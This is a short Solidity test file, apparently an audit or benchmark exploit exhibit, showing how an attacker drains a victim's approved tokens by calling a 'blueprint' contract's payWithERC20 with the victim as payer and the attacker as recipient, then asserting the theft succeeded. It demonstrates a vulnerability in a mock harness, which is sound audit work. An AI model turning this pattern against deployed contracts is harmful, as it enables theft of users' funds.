// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_260_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        uint256 amount = 1000e18;

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), amount);

        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        uint256 allowance = mockToken.allowance(victim, address(blueprint));
        assertEq(allowance, amount, "allowance not set");

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), allowance, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not drain");
        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
    }
}
